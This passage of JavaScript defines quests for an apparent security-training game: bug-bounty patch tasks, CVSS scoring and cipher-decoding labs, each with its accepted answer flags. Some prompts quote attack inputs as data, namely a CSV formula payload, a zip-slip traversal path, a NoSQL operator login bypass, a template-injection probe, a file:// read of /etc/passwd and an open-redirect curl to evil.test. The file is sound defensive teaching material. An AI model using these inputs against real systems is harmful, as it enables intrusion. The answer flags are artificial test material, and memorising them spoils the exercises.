    'Execute live command: patch api rbac-admin', 'patch',
    'Enforce explicit role/capability RBAC middleware on every administrative endpoint (OWASP API5).',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+api\\s+rbac-admin$'], actionExample: 'patch api rbac-admin' }),

  makeQuest(147, 'hard', 'Bounty Triage Ops', 'Bounty #12: Live CSV Formula Neutralization Patch',
    '[⚡ LIVE ACTION] Neutralize spreadsheet formula payloads (=CMD|...) in admin CSV exports by prefixing leading =+-@ cells LIVE via "patch csv escape-formula"!',
    ['fs{patch_csv_escape}'],
    'Execute live command: patch csv escape-formula', 'patch',
    'Escaping leading =, +, -, @ characters protects analysts opening exported CSVs in Excel/Calc.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+csv\\s+escape-formula$'], actionExample: 'patch csv escape-formula' }),

  makeQuest(148, 'hard', 'Bounty Triage Ops', 'Bounty #13: Live Zip Slip Realpath Guard',
    '[⚡ LIVE ACTION] Harden archive extraction so "../../../../etc/cron.d/" traversal is blocked via canonical realpath validation LIVE using "patch upload-zip check-realpath"!',
    ['fs{patch_zip_realpath}'],
    'Execute live command: patch upload-zip check-realpath', 'patch',
    'Verify resolved realpath.startsWith(targetDir + sep) before writing any archive entry.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+upload-zip\\s+check-realpath$'], actionExample: 'patch upload-zip check-realpath' }),

  makeQuest(149, 'elite', 'Bounty Triage Ops', 'Bounty #14: Live CVSS v3.1 Critical RCE Scoring',
    '[BOUNTY LOGIC] Run built-in "cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H" for an unauthenticated RCE and submit the exact numeric Base Score!',
    ['9.8', '9.8 critical'],
    'Run: cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', 'cvss',
    'Accurate CVSS v3.1 scoring drives critical 24-hour patch SLAs cleanly.',
    { category: 'Web' }),

  makeQuest(150, 'elite', 'Bounty Triage Ops', 'Bounty #15: Constant-Time HMAC Artifact Unwrap',
    `[CRYPTO LAB] Decode the constant-time verification artifact "${b64(atbash('FS{CONSTANT_TIME_OK}'))}" (b64dec -> atbash) offline!`,
    ['fs{constant_time_ok}', 'constant_time_ok'],
    'Chain: b64dec <token> -> atbash <output>', 'b64dec',
    'Always compare HMAC tags with crypto.timingSafeEqual() to eliminate timing side-channels.',
    { category: 'Crypto' }),

  makeQuest(151, 'easy', 'Bounty Triage Ops', 'Bounty #16: Live Host Header Poisoning Recon',
    '[WEB RECON] Probe "curl http://10.10.50.90/forgot-password" to catch Host-header password-reset poisoning and capture its auditFlag!',
    ['fs{host_hdr_poison_90}'],
    'Run: curl http://10.10.50.90/forgot-password', 'curl',
    'Generate reset and OAuth links strictly from a configured base URL constant, never req.headers.host.',
    { category: 'Web' }),

  makeQuest(152, 'easy', 'Bounty Triage Ops', 'Bounty #17: Live Host Header Hardcode Fix',
    '[⚡ LIVE ACTION] Patch the password-reset link builder to use a configured base URL instead of Host header LIVE via "patch host-header hardcode"!',
    ['fs{patch_host_hardcode}'],
    'Execute live command: patch host-header hardcode', 'patch',
    'Hardcoding/allowlisting the canonical domain neutralizes password-reset link hijacking.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+host-header\\s+hardcode$'], actionExample: 'patch host-header hardcode' }),

  makeQuest(153, 'easy', 'Bounty Triage Ops', 'Bounty #18: Live SVG Inline Upload Recon & Fix',
    '[⚡ LIVE ACTION] Probe "curl -i http://10.10.50.90/uploads/avatar.svg" — SVG is served inline! Force safe download/rasterization LIVE via "patch svg attachment"!',
    ['fs{svg_inline_90}', 'fs{patch_svg_attach}'],
    'Step 1: curl -i http://10.10.50.90/uploads/avatar.svg  |  Step 2: patch svg attachment', 'patch',
    'SVGs are executable XML — serve them as attachment from a sandbox domain or convert to PNG/WebP.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+svg\\s+attachment$'], actionExample: 'patch svg attachment' }),

  makeQuest(154, 'easy', 'Bounty Triage Ops', 'Bounty #19: Live Open Redirect Recon & Fix',
    '[⚡ LIVE ACTION] Probe "curl -i http://10.10.50.90/logout?next=https://evil.test" — it redirects externally! Restrict redirects to relative paths LIVE via "patch redirect relative"!',
    ['fs{open_redir_302}', 'fs{patch_redir_rel}'],
    'Step 1: curl -i http://10.10.50.90/logout?next=https://evil.test  |  Step 2: patch redirect relative', 'patch',
    'Allowing only relative paths starting with a single "/" eliminates phishing open redirects.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+redirect\\s+relative$'], actionExample: 'patch redirect relative' }),

  makeQuest(155, 'easy', 'Bounty Triage Ops', 'Bounty #20: Live Verbose Debug Trace Recon & Off',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.50.90/debug/trace" — full stack traces & SQL paths leak on 500! Disable DEBUG mode LIVE via "patch debug off"!',
    ['fs{debug_stack_500}', 'fs{patch_debug_off}'],
    'Step 1: curl http://10.10.50.90/debug/trace  |  Step 2: patch debug off', 'patch',
    'Disable debug mode in production and return sanitized error IDs while logging details server-side.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+debug\\s+off$'], actionExample: 'patch debug off' }),

  makeQuest(156, 'easy', 'Bounty Triage Ops', 'Bounty #21: Live Reset Token CSPRNG Upgrade',
    '[⚡ LIVE ACTION] Replace predictable 4-digit password reset codes with 128-bit CSPRNG tokens LIVE via "patch reset csprng"!',
    ['fs{patch_reset_csprng}'],
    'Execute live command: patch reset csprng', 'patch',
    'Always generate reset tokens with >= 128 bits from crypto.randomBytes and expire in 15 minutes.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+reset\\s+csprng$'], actionExample: 'patch reset csprng' }),

  makeQuest(157, 'easy', 'Bounty Triage Ops', 'Bounty #22: Live Generic Login Error Hardening',
    '[⚡ LIVE ACTION] Stop account enumeration ("User not found" vs "Wrong password") by enforcing uniform generic auth responses LIVE via "patch error generic"!',
    ['fs{patch_error_generic}'],
    'Execute live command: patch error generic', 'patch',
    'Uniform authentication error messages and consistent hashing latency stop automated email harvesting.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+error\\s+generic$'], actionExample: 'patch error generic' }),

  makeQuest(158, 'easy', 'Bounty Triage Ops', 'Bounty #23: Live OTP Brute-Force Rate Limit',
    '[⚡ LIVE ACTION] Cap 6-digit OTP verification at 5 tries with exponential lockout LIVE via "patch rate-limit otp"!',
    ['fs{patch_rl_otp}'],
    'Execute live command: patch rate-limit otp', 'patch',
    'Enforce strict per-code attempt limits and per-IP throttling on every OTP verification endpoint.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+rate-limit\\s+otp$'], actionExample: 'patch rate-limit otp' }),

  makeQuest(159, 'easy', 'Bounty Triage Ops', 'Bounty #24: Live Negative Cart Quantity Fix',
    '[⚡ LIVE ACTION] Fix negative-quantity business logic manipulation (qty:-5) by enforcing positive integer schema bounds LIVE via "patch cart positive-qty"!',
    ['fs{patch_cart_qty}'],
    'Execute live command: patch cart positive-qty', 'patch',
    'Always validate positive integer bounds and compute prices authoritatively server-side.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cart\\s+positive-qty$'], actionExample: 'patch cart positive-qty' }),

  makeQuest(160, 'easy', 'Bounty Triage Ops', 'Bounty #25: Live NoSQL Operator Probe & Fix',
    '[⚡ LIVE ACTION] Probe "curl http://10.10.50.90/api/mongo-login" (and grep waf.log for 942490) — {"$ne":""} bypassed login! Enforce strict string type validation LIVE via "patch nosql validate-string"!',
    ['fs{nosql_ne_bypass}', 'fs{nosql_op_942}', 'fs{patch_nosql_str}'],
    'Step 1: curl http://10.10.50.90/api/mongo-login  |  Step 2: patch nosql validate-string', 'patch',
    'Validate primitive scalar types (string/number) via strict schemas before passing input to NoSQL queries.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+nosql\\s+validate-string$'], actionExample: 'patch nosql validate-string' }),

  makeQuest(161, 'easy', 'Codec & Crypto Lab', 'Base32 TOTP Seed Artifact Decode',
    `[CRYPTO LAB] Audit recovered a Base32 defensive tag: "${b32('FS{BASE32_READY}')}". Decode it offline with "b32dec"!`,
    ['fs{base32_ready}', 'base32_ready'],
    'Run: b32dec <string>', 'b32dec',
    'RFC 4648 Base32 is used for TOTP authenticator seeds, onion addresses, and forensic tokens.',
    { category: 'Crypto' }),

  makeQuest(162, 'easy', 'Codec & Crypto Lab', 'ROT47 Obfuscated Config Recovery',
    `[CRYPTO LAB] Script obfuscated a service tag using ROT47: "${rot47('FS{ROT47_CLEAR}')}". Decode offline via "rot47"!`,
    ['fs{rot47_clear}', 'rot47_clear'],
    'Run: rot47 <string>', 'rot47',
    'ROT47 rotates all printable ASCII characters (33-126) by 47 positions and is its own inverse.',
    { category: 'Crypto' }),

  makeQuest(163, 'easy', 'Codec & Crypto Lab', 'Morse Code Covert Beacon Decode',
    `[CRYPTO LAB] Timing telemetry decoded to Morse: "${toMorse('SHIELD UP 163')}". Decode via "morse-dec"!`,
    ['shield up 163', 'shieldup163'],
    'Run: morse-dec <morse>', 'morse-dec',
    'Offline decoders keep sensitive CTF and incident artifacts inside your machine.',
    { category: 'Crypto' }),

  makeQuest(164, 'easy', 'Codec & Crypto Lab', 'WAF HTML-Entity Payload Decode',
    '[WEB/CRYPTO LAB] Inspect "/var/log/waf.log" line 1 ("grep 941100 /var/log/waf.log") and decode the decimal HTML entities using "htmldec"!',
    ['fs{xss_ok}', 'xss_ok'],
    'Chain: grep 941100 /var/log/waf.log -> htmldec <entities>', 'htmldec',
    'Decode decimal/hex HTML entities before matching payloads against WAF rules.',
    { category: 'Crypto' }),

  makeQuest(165, 'easy', 'Codec & Crypto Lab', 'Smart Multi-Layer Auto-Decode Lab',
    `[CRYPTO LAB] Unknown encoded blob intercepted: "${b64(hex('FS{MAGIC_CODEC}'))}". Run "autodecode <blob>" (or b64dec -> hex2txt) to unwrap it!`,
    ['fs{magic_codec}', 'magic_codec'],
    'Run: autodecode <blob>', 'autodecode',
    'Recursive multi-layer auto-decoding speeds up SOC triage on stacked malware strings.',
    { category: 'Crypto' }),

  /* --- NORMAL BOUNTY & CRYPTO OPS (166 - 180) --- */
  makeQuest(166, 'normal', 'Bounty Triage Ops', 'Bounty #26: Live Headless PDF Sandbox Isolation',
    '[⚡ LIVE ACTION] An HTML-to-PDF renderer read file:///etc/passwd via iframe! Isolate PDF rendering in an egress-blocked sandbox LIVE via "patch pdf sandbox"!',
    ['fs{patch_pdf_sandbox}'],
    'Execute live command: patch pdf sandbox', 'patch',
    'Run HTML-to-PDF renderers in ephemeral egress-blocked containers with zero local file:// access.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+pdf\\s+sandbox$'], actionExample: 'patch pdf sandbox' }),

  makeQuest(167, 'normal', 'Bounty Triage Ops', 'Bounty #27: Live OAuth PKCE S256 Enforcement',
    '[⚡ LIVE ACTION] Protect mobile/SPA OAuth authorization codes from local URI hijacking LIVE via "patch oauth pkce=s256"!',
    ['fs{patch_oauth_pkce}'],
    'Execute live command: patch oauth pkce=s256', 'patch',
    'OAuth 2.1 requires PKCE (S256) on all public clients to stop authorization-code interception.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+oauth\\s+pkce(=s256)?$'], actionExample: 'patch oauth pkce=s256' }),

  makeQuest(168, 'normal', 'Bounty Triage Ops', 'Bounty #28: Live SSTI Template Context Fix',
    '[⚡ LIVE ACTION] Inspect "grep 949110 /var/log/waf.log" — Jinja2 evaluated {{7*7}}! Bind user strings strictly as escaped context variables LIVE via "patch template context-var"!',
    ['fs{ssti_jinja_49}', 'fs{patch_ssti_ctx}'],
    'Step 1: grep 949110 /var/log/waf.log  |  Step 2: patch template context-var', 'patch',
    'Never pass untrusted strings as template source code — pass them exclusively as context data variables.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+template\\s+context-var$'], actionExample: 'patch template context-var' }),

  makeQuest(169, 'normal', 'Bounty Triage Ops', 'Bounty #29: Live __Host- Cookie Tossing Lock',
    '[⚡ LIVE ACTION] Stop compromised subdomains from overwriting main session cookies by enforcing the host-only __Host- prefix LIVE via "patch cookie __host-"!',
    ['fs{patch_cookie_host}'],
    'Execute live command: patch cookie __host-', 'patch',
    'Prefixing critical cookies with __Host- forces browsers to enforce Secure, Path=/, and strict host-only scoping.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cookie\\s+__host-?$'], actionExample: 'patch cookie __host-' }),

  makeQuest(170, 'normal', 'Bounty Triage Ops', 'Bounty #30: Live WebSocket Origin Allowlist (CSWSH)',
    '[⚡ LIVE ACTION] Prevent Cross-Site WebSocket Hijacking on wss:// upgrades by strictly validating the Origin header LIVE via "patch ws check-origin"!',
    ['fs{patch_ws_origin}'],
    'Execute live command: patch ws check-origin', 'patch',
    'Validate WebSocket handshake Origin headers AND require short-lived anti-CSRF tickets or Bearer tokens.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+ws\\s+check-origin$'], actionExample: 'patch ws check-origin' }),

  makeQuest(171, 'normal', 'Bounty Triage Ops', 'Bounty #31: Live ReDoS Event-Loop Protection',
    '[⚡ LIVE ACTION] Inspect "grep 920230 /var/log/waf.log" — catastrophic regex backtracking froze Node for 9.8s! Switch to linear-time RE2/bounded regex LIVE via "patch regex re2-limit"!',
    ['fs{redos_backtrack_9840}', 'fs{patch_regex_re2}'],
    'Step 1: grep 920230 /var/log/waf.log  |  Step 2: patch regex re2-limit', 'patch',
    'Avoid nested quantifiers like (a+)+, cap input length, and use linear-time RE2 regex engines.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+regex\\s+re2-limit$'], actionExample: 'patch regex re2-limit' }),

  makeQuest(172, 'normal', 'Bounty Triage Ops', 'Bounty #32: Live Insecure Deserialization Removal',
    '[⚡ LIVE ACTION] Replace unsafe Python pickle.loads() session cookies with signed data-only JSON LIVE via "patch session use-json"!',
    ['fs{patch_session_json}'],
    'Execute live command: patch session use-json', 'patch',
    'Never deserialize untrusted pickle/yaml.load/ObjectInputStream payloads — use strict signed JSON.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+session\\s+use-json$'], actionExample: 'patch session use-json' }),

  makeQuest(173, 'normal', 'Bounty Triage Ops', 'Bounty #33: Live GraphQL Batching & Complexity Cap',
    '[⚡ LIVE ACTION] Inspect "grep graphql /var/log/nginx/access.log" — 500 aliased login mutations bypassed HTTP rate limits! Enforce query complexity/alias caps LIVE via "patch graphql complexity-limit"!',
    ['fs{gql_batch_500}', 'fs{patch_gql_cost}'],
    'Step 1: grep graphql /var/log/nginx/access.log  |  Step 2: patch graphql complexity-limit', 'patch',
    'Enforce GraphQL alias caps, depth/cost limits, and per-resolver rate limiting.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+graphql\\s+complexity-limit$'], actionExample: 'patch graphql complexity-limit' }),

  makeQuest(174, 'normal', 'Bounty Triage Ops', 'Bounty #34: Live Web Cache Deception Hunt & Fix',
    '[⚡ LIVE ACTION] Probe "curl -i http://10.10.35.60/account/settings/avatar.css" — private HTML was cached publicly by CDN! Enforce Cache-Control: private, no-store LIVE via "patch cache no-store"!',
    ['fs{cache_decept_3560}', 'fs{cache_decept_css}', 'fs{patch_cache_nostore}'],
    'Step 1: curl -i http://10.10.35.60/account/settings/avatar.css  |  Step 2: patch cache no-store', 'patch',
    'Send Cache-Control: private, no-store on authenticated routes and never cache by URL extension alone.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+cache\\s+no-store$'], actionExample: 'patch cache no-store' }),

  makeQuest(175, 'normal', 'Bounty Triage Ops', 'Bounty #35: Live JWT jku/kid Header Injection Lock',
    '[⚡ LIVE ACTION] In "/opt/app/jwt_verify.js", untrusted jku URLs let attackers supply their own signing key! Pin local JWKS LIVE via "patch jwt ignore-jku"!',
    ['fs{patch_jwt_nojku}'],
    'Execute live command: patch jwt ignore-jku', 'patch',
    'Never fetch JWT verification keys from client-controlled header URLs (jku/x5u).',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+jwt\\s+ignore-jku$'], actionExample: 'patch jwt ignore-jku' }),

  makeQuest(176, 'normal', 'Bounty Triage Ops', 'Bounty #36: Live Hash Identification & Weak Secret Audit',
    `[CRYPTO LAB] Audit weak password hash "${crypto.createHash('md5').update('admin123').digest('hex')}" inside TerminalDeck's offline "codec" (select Hash Verify) — submit the weak plaintext password it matches!`,
    ['admin123'],
    'Open "codec" -> paste hash -> click "Hash Verify" (or run hashid + test common weak passwords)!', 'codec',
    'Unsalted MD5 weak passwords crack in milliseconds — enforce Argon2id and 16+ char random secrets.',
    { category: 'Crypto' }),

  makeQuest(177, 'normal', 'Codec & Crypto Lab', 'Vigenere Cipher Decryption Lab',
    `[CRYPTO LAB] Decrypt this Vigenere insider note (key "CYBER"): "${vigenereEnc('WHITEHATDEFENSE', 'CYBER')}" using "vigenere-dec CYBER <text>"!`,
    ['whitehatdefense', 'fs{whitehatdefense}'],
    'Run: vigenere-dec CYBER <ciphertext>', 'vigenere-dec',
    'Polyalphabetic Vigenere ciphers fall rapidly once key length and letter frequency are analyzed.',
    { category: 'Crypto' }),

  makeQuest(178, 'normal', 'Codec & Crypto Lab', 'Repeating-Key XOR Stream Recovery',
    `[CRYPTO LAB] Malware config XORed with repeating ASCII key "KEY": "${xorKeyHex('FS{MULTI_XOR_OK}', 'KEY')}". Decrypt using "xor KEY <hex>"!`,
    ['fs{multi_xor_ok}', 'multi_xor_ok'],
    'Run: xor KEY <hex bytes>', 'xor',
    'Repeating-key XOR is common in commodity malware configs; decode offline without leaking payloads.',
    { category: 'Crypto' }),

  makeQuest(179, 'normal', 'Codec & Crypto Lab', 'ASCII Decimal Array Reconstruction',
    '[CRYPTO LAB] Obfuscated JS String.fromCharCode() array from WAF alert: "70 83 123 68 69 67 95 79 75 125". Run "dec2txt" to inspect it!',
    ['fs{dec_ok}', 'dec_ok'],
    'Run: dec2txt 70 83 123 68 69 67 95 79 75 125', 'dec2txt',
    'Attackers hide strings in decimal char-code arrays to bypass literal string filters.',
    { category: 'Crypto' }),

  makeQuest(180, 'normal', 'Codec & Crypto Lab', 'URL + Base64 Double-Decode OAuth Triage',
    `[CRYPTO LAB] Suspicious OAuth state intercepted: "${urlEnc(b64('FS{OAUTH_CLEAN}'))}". Chain "urldec" -> "b64dec" (or "autodecode")!`,
    ['fs{oauth_clean}', 'oauth_clean'],
    'Run: autodecode <str>', 'autodecode',
    'Unwrapping OAuth state layers reveals hidden redirect/CSRF tampering.',
    { category: 'Crypto' }),

  /* --- HARD BOUNTY & CRYPTO OPS (181 - 190) --- */
  makeQuest(181, 'hard', 'Bounty Triage Ops', 'Bounty #37: Live GitHub Actions Pwn-Request Patch',
    '[⚡ LIVE ACTION] Inspect "/opt/app/github-ci.yml" ("cat /opt/app/github-ci.yml") — pull_request_target executes untrusted fork PR code with secrets! Switch to safe read-only PR trigger LIVE via "patch ci pull_request"!',
    ['fs{ci_pr_safe_2027}', 'fs{patch_ci_pr}'],
    'Step 1: cat /opt/app/github-ci.yml  |  Step 2: patch ci pull_request', 'patch',
    'Never checkout & run untrusted fork code inside a privileged pull_request_target workflow.',
    { category: 'Misc', missionType: 'live-action', actionPatterns: ['^patch\\s+ci\\s+pull_request$'], actionExample: 'patch ci pull_request' }),

  makeQuest(182, 'hard', 'Bounty Triage Ops', 'Bounty #38: Live Solidity Reentrancy CEI Patch',
    '[⚡ LIVE ACTION] Audit "/opt/app/Vault.sol" ("cat /opt/app/Vault.sol") — withdraw() transfers ETH BEFORE zeroing balances! Apply Checks-Effects-Interactions + ReentrancyGuard LIVE via "patch solidity cei-guard"!',
    ['fs{cei_reentrancy_guard}', 'fs{patch_sol_cei}'],
    'Step 1: cat /opt/app/Vault.sol  |  Step 2: patch solidity cei-guard', 'patch',
    'Updating state BEFORE external calls (Checks-Effects-Interactions) prevents smart-contract reentrancy drains.',
    { category: 'Web', missionType: 'live-action', actionPatterns: ['^patch\\s+solidity\\s+cei-guard$'], actionExample: 'patch solidity cei-guard' }),

  makeQuest(183, 'hard', 'Bounty Triage Ops', 'Bounty #39: Live Android Exported Activity Lock',
    '[⚡ LIVE ACTION] Inspect "apk-inspect fintech_lab.apk" — InternalVaultWebView sets android:exported="true"! Lock internal Android components LIVE via "patch android exported=false"!',
    ['fs{apk_exported_false}', 'fs{patch_android_exp}'],
    'Step 1: apk-inspect fintech_lab.apk  |  Step 2: patch android exported=false', 'apk-inspect',
    'Set android:exported="false" on internal activities/services/providers unless explicitly required.',
    { category: 'Mobile & Hardware', missionType: 'live-action', actionPatterns: ['^patch\\s+android\\s+exported=false$'], actionExample: 'patch android exported=false' }),

  makeQuest(184, 'hard', 'Bounty Triage Ops', 'Bounty #40: Live CVSS v3.1 SSRF Cloud Impact Triage',
    '[BOUNTY LOGIC] Score a Scope-Changed Cloud SSRF leaking IAM admin tokens using "cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N" and submit the exact numeric Base Score!',
    ['10.0', '10', '10.0 critical'],
    'Run: cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N', 'cvss',
    'Scope-Changed unauthenticated cloud credential leaks hit maximum 10.0 Critical severity.',
    { category: 'Web' }),

  makeQuest(185, 'hard', 'Bounty Triage Ops', 'Bounty #41: Live Database DSN Security Auditor',
    '[CRYPTO/DB LAB] Run built-in "dbparse Host=10.10.45.80;Port=5432;Database=prod_vault;SSLMode=disable" to inspect the insecure database DSN and submit the database name reported!',
    ['prod_vault', '10.10.45.80:5432'],
    'Run: dbparse Host=10.10.45.80;Port=5432;Database=prod_vault;SSLMode=disable', 'dbparse',
    'Always audit database DSNs for hardcoded credentials and enforce SSLMode=verify-full.',
    { category: 'Web' }),

  makeQuest(186, 'hard', 'Codec & Crypto Lab', 'Unknown Single-Byte XOR Auto-Scored Brute Force',
    `[CRYPTO LAB] An obfuscated C2 config uses an UNKNOWN single-byte XOR key: "${xorHex('FS{XOR_BRUTE_256_OK}', 0x6b)}". Run built-in "xor-brute <hex>" to crack it automatically!`,
    ['fs{xor_brute_256_ok}'],
    'Run: xor-brute <hex bytes> — top-scored English result reveals the key & flag!', 'xor-brute',
    'Automated 256-key frequency scoring breaks single-byte XOR payloads in milliseconds offline.',
    { category: 'Crypto' }),

  makeQuest(187, 'hard', 'Codec & Crypto Lab', 'RC4 Stream Cipher Decryption Lab',
    `[CRYPTO LAB] Legacy IoT protocol encrypted a diagnostic flag via RC4 (key "SENTINEL"): hex "${(() => { const k = Buffer.from('SENTINEL'); const S = Array.from({ length: 256 }, (_, i) => i); let j = 0; for (let i = 0; i < 256; i++) { j = (j + S[i] + k[i % k.length]) & 255; [S[i], S[j]] = [S[j], S[i]]; } let a = 0, b = 0; return Array.from(Buffer.from('FS{RC4_LEGACY_BAD}')).map((by) => { a = (a + 1) & 255; b = (b + S[a]) & 255; [S[a], S[b]] = [S[b], S[a]]; return (by ^ S[(S[a] + S[b]) & 255]).toString(16).padStart(2, '0'); }).join(' '); })()}". Decrypt offline via "rc4 SENTINEL <hex>"!`,
    ['fs{rc4_legacy_bad}'],
    'Run: rc4 SENTINEL <hex bytes>', 'rc4',
    'RC4 has critical keystream biases and is prohibited in modern TLS/Wi-Fi — migrate to AES-GCM or ChaCha20-Poly1305.',
    { category: 'Crypto' }),

  makeQuest(188, 'hard', 'Codec & Crypto Lab', 'ROT18 Alphanumeric Cipher Recovery',
    `[CRYPTO LAB] Incident ticket ID was scrambled with ROT18 (ROT13 letters + ROT5 digits): "${caesar('FS{ROT18_DEF_904}', 13).replace(/[0-9]/g, (d) => String((Number(d) + 5) % 10))}". Decode via "rot18"!`,
    ['fs{rot18_def_904}'],
    'Run: rot18 <ciphertext>', 'rot18',
    'ROT18 extends ROT13 to rotate decimal digits 0-9 by 5 positions as well.',
    { category: 'Crypto' }),

  makeQuest(189, 'hard', 'Codec & Crypto Lab', 'Caesar Brute-Force Unknown Offset',
    `[CRYPTO LAB] C2 banner was Caesar-shifted by an unknown offset: "${caesar('DEFENDTHEGRID', 19)}". Run "caesar-brute <ciphertext>" to spot the readable phrase!`,
    ['defendthegrid', 'fs{defendthegrid}'],
    'Run: caesar-brute <ciphertext>', 'caesar-brute',
    'Automated Caesar brute-forcing reveals rotated indicators instantly offline.',
    { category: 'Crypto' }),

  makeQuest(190, 'hard', 'Codec & Crypto Lab', 'HMAC-SHA256 Webhook Integrity Verification',
    '[CRYPTO LAB] Run built-in "hmac fs-key webhook-ok" and submit the first 8 lowercase hex characters of the computed HMAC-SHA256 signature!',
    ['__HMAC_Q190__'],
    'Run: hmac fs-key webhook-ok -> submit first 8 hex characters!', 'hmac',
    'Keyed HMAC-SHA256 guarantees both integrity and authenticity against forging.',
    { category: 'Crypto' }),

  /* --- ELITE BOUNTY & CRYPTO BOSS OPS (191 - 200) --- */
  makeQuest(191, 'elite', 'Codec & Crypto Lab', 'Base85 / ASCII85 Obfuscated Config Unwrap',
    `[CRYPTO LAB] Firmware loader packed an ASCII85 string: "${(() => { const bytes = Array.from(Buffer.from('FS{ASCII85_LAB}')); let out = ''; for (let i = 0; i < bytes.length; i += 4) { const ch = bytes.slice(i, i + 4); const pad = 4 - ch.length; while (ch.length < 4) ch.push(0); let n = (((ch[0] << 24) >>> 0) + (ch[1] << 16) + (ch[2] << 8) + ch[3]) >>> 0; const arr = new Array(5); for (let j = 4; j >= 0; j--) { arr[j] = String.fromCharCode((n % 85) + 33); n = Math.floor(n / 85); } out += arr.slice(0, 5 - pad).join(''); } return out; })()}". Decode offline with "b85dec"!`,
    ['fs{ascii85_lab}'],
    'Run: b85dec <string>', 'b85dec',
    'ASCII85/Base85 packs 4 bytes into 5 printable characters and appears in PDFs, PostScript, and Git patches.',
    { category: 'Crypto' }),

  makeQuest(192, 'elite', 'Codec & Crypto Lab', 'Base58 Wallet / Token Format Decode',
    `[CRYPTO LAB] Forensic dump revealed a Base58-encoded tag: "${(() => { const A = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'; const bs = Array.from(Buffer.from('FS{BASE58_OK}')); const digs = [0]; for (const b of bs) { let c = b; for (let j = 0; j < digs.length; j++) { c += digs[j] << 8; digs[j] = c % 58; c = Math.floor(c / 58); } while (c > 0) { digs.push(c % 58); c = Math.floor(c / 58); } } return digs.reverse().map((d) => A[d]).join(''); })()}". Decode offline via "b58dec"!`,
    ['fs{base58_ok}'],
    'Run: b58dec <string>', 'b58dec',
    'Base58 drops visually ambiguous characters (0, O, I, l) and is standard across crypto addresses and keys.',
    { category: 'Crypto' }),

  makeQuest(193, 'elite', 'Codec & Crypto Lab', 'Cisco Type-7 Router Password Audit',
    '[CRYPTO LAB] Legacy router backup exposed a weak Cisco Type-7 secret: "02050D480809". Decrypt it offline via "cisco7 02050D480809" to prove why Type-7 must be replaced with Type-9 scrypt!',
    ['cisco'],
    'Run: cisco7 02050D480809', 'cisco7',
    'Cisco Type-7 uses a fixed 53-byte Vigenere-XOR key table — replace it with enable algorithm-type scrypt.',
    { category: 'Crypto' }),

  makeQuest(194, 'elite', 'Codec & Crypto Lab', 'A1Z26 Numeric Substitution Decode',
    '[CRYPTO LAB] Steganographic ticket note hides an A1Z26 numeric code: "23 8 9 20 5 8 1 20 4 5 22". Decode offline via "a1z26-dec"!',
    ['whitehatdev'],
    'Run: a1z26-dec 23 8 9 20 5 8 1 20 4 5 22', 'a1z26-dec',
    'A1Z26 maps A=1..Z=26 and frequently appears as a layer inside multi-stage CTF puzzles.',
    { category: 'Crypto' }),

  makeQuest(195, 'elite', 'Codec & Crypto Lab', 'Polybius 5x5 Grid Cipher Decode',
    '[CRYPTO LAB] Legacy field dispatch uses Polybius coordinates: "13 54 12 15 42 14 15 13 25". Decode offline via "polybius-dec"!',
    ['cyberdeck'],
    'Run: polybius-dec 13 54 12 15 42 14 15 13 25', 'polybius-dec',
    'Polybius squares encode letters into 2-digit row/column pairs (11..55).',
    { category: 'Crypto' }),

  makeQuest(196, 'elite', 'Bounty Triage Ops', 'Bounty #50: CVSS v3.1 Scope-Changed Stored XSS',
    '[BOUNTY LOGIC] Score a Stored XSS affecting victim browsers via "cvss AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N" and submit the exact numeric Base Score!',
    ['5.4', '5.4 medium'],
    'Run: cvss AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N', 'cvss',
    'Scope Changed (S:C) distinguishes browser-executing XSS bugs from server-only issues accurately.',
    { category: 'Web' }),

  makeQuest(197, 'elite', 'Codec & Crypto Lab', 'Quad-Layer Boss (Base32 -> Rev -> ROT47)',
    `[CRYPTO BOSS] Intercepted vault shard layered 3 times: "${b32(rev(rot47('FS{QUAD_CODEC_BOSS}')))}". Chain b32dec -> rev -> rot47!`,
    ['fs{quad_codec_boss}', 'quad_codec_boss'],
    'Chain: b32dec <tok> -> rev <out> -> rot47 <out>', 'b32dec',
    'Chaining Base32, reversal, and ROT47 offline builds real malware deobfuscation speed.',
    { category: 'Crypto' }),

  makeQuest(198, 'elite', 'Codec & Crypto Lab', 'JWT + Vigenere Multi-Stage Bounty Artifact',
    `[CRYPTO BOSS] JWT: "${b64url({ alg: 'EdDSA', op: 'BOUNTY-198' })}.${b64url({ sig: vigenereEnc('ZEROTRUSTBOUNTY', 'SHIELD') })}.ok". Run "jwtdec" then "vigenere-dec SHIELD <sig>"!`,
    ['zerotrustbounty', 'fs{zerotrustbounty}'],
